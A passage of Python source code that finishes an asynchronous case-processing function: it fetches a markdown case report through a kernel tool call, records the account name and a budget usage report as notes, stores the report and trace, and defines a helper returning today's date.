    report = ""
    try:
        data = await kernel.call(
            "case_report",
            {"case_id": result.case_id, "format": "markdown"},
        )
        report = str(data.get("markdown", "")) if isinstance(data, dict) else ""
    except ToolCallError:
        report = ""
    result.notes["account"] = os.environ.get("TIA_ACCOUNT") or "anonymous (no login)"
    result.notes["budget_debug"] = kernel.usage_report()
    if result.case_id:
        get_runtime().store.merge_case_notes(result.case_id, result.notes)
    result.report = report
    if result.case_id and report:
        get_runtime().store.set_case_report(result.case_id, report)
        write_case_report(get_runtime().store, result.case_id)
    result.trace = kernel.trace
    return result


def _today() -> str:
    return _dt.date.today().isoformat()
